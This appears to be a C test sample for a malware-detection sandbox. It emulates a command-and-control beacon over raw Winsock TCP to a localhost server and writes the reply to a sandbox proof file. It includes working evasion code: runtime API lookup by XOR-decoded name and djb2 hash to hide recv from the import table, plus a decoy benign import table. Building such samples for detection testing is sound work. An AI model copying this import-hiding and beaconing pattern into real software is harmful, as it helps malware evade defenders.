// SAMPLE: g6_04 | TCPWinsock | Group: C2 Network & Exfiltration
// Technique: Raw TCP Stream via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_04_tcp_winsock.exe g6_04_tcp_winsock.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_04_tcp_winsock\r\n"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096

static volatile unsigned int c1_pv = 0u;
#ifndef C1_OP_RESOLVE
#define C1_OP_RESOLVE
/* Operator helper: runtime API resolution by name and by hash.
   Removing the static import is the point: the API name never appears in the
   PE import table nor in the string table. */
__attribute__((used))
static void (*const c1_benign_iat[])(void) = {
    (void (*)(void))&GetNativeSystemInfo,
    (void (*)(void))&GlobalMemoryStatusEx,
    (void (*)(void))&GetDiskFreeSpaceExA,
    (void (*)(void))&GetSystemDirectoryA
};
static __attribute__((noinline)) void *c1_gpa(const char *n)
{
    static const char *mods[] = {
        "kernel32.dll", "advapi32.dll", "user32.dll", "shell32.dll",
        "wininet.dll", "winhttp.dll", "ws2_32.dll", "iphlpapi.dll",
        "psapi.dll", "netapi32.dll", "ole32.dll", "oleaut32.dll", 0
    };
    int i;
    for (i = 0; mods[i]; ++i) {
        HMODULE h = GetModuleHandleA(mods[i]);
        void *p;
        if (!h) h = LoadLibraryA(mods[i]);
        if (!h) continue;
        p = (void *)GetProcAddress(h, n);
        if (p) return p;
    }
    return 0;
}

static unsigned int c1_djb2(const unsigned char *s)
{
    unsigned int h = 5381u;
    while (*s) h = ((h << 5) + h) + (unsigned int)(*s++);
    return h;
}

static __attribute__((noinline)) void *c1_gpah(unsigned int want, unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    char *name;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    name = (char *)b;
    if (c1_djb2((const unsigned char *)name) != want) return 0;
    return c1_gpa(name);
}
#define C1_FN(name) ((__typeof__(&(name)))c1_gpa(#name))
#endif

static __attribute__((noinline)) void c1_main_prelude(void)
{
    c1_pv = c1_pv + 1u;
}

int main(void) {
    c1_main_prelude();
    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;

    /* Initialise Winsock */
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_04] WSAStartup failed: %d\n", WSAGetLastError());
        return EXIT_FAILURE;
    }

    /* Create TCP socket */
    sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, "[g6_04] socket() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Set up server address */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = htons((u_short)C2_PORT);
    server.sin_addr.s_addr = inet_addr(C2_HOST);

    /* Connect to C2 server */
    if (connect(sock, (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] connect() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Send beacon string */
    int sendLen = (int)strlen(BEACON_MSG);
    if (send(sock, BEACON_MSG, sendLen, 0) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] send() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Blocking receive — wait for server proof line */
    bytesRecv = ((__typeof__(&recv))c1_gpah(0x7c9d4d95u, (unsigned char[]){0x46, 0x5e, 0x21, 0x3f}, 4, 0x34u))(sock, recvBuf, sizeof(recvBuf) - 1, 0);
    if (bytesRecv == SOCKET_ERROR) {
        fprintf(stderr, "[g6_04] recv() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_04] No data received from C2 server — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_04] CreateFileA proof failed: %lu\n", GetLastError());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_04] TCP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (sock != INVALID_SOCKET) closesocket(sock);
    WSACleanup();
    return ret;
}
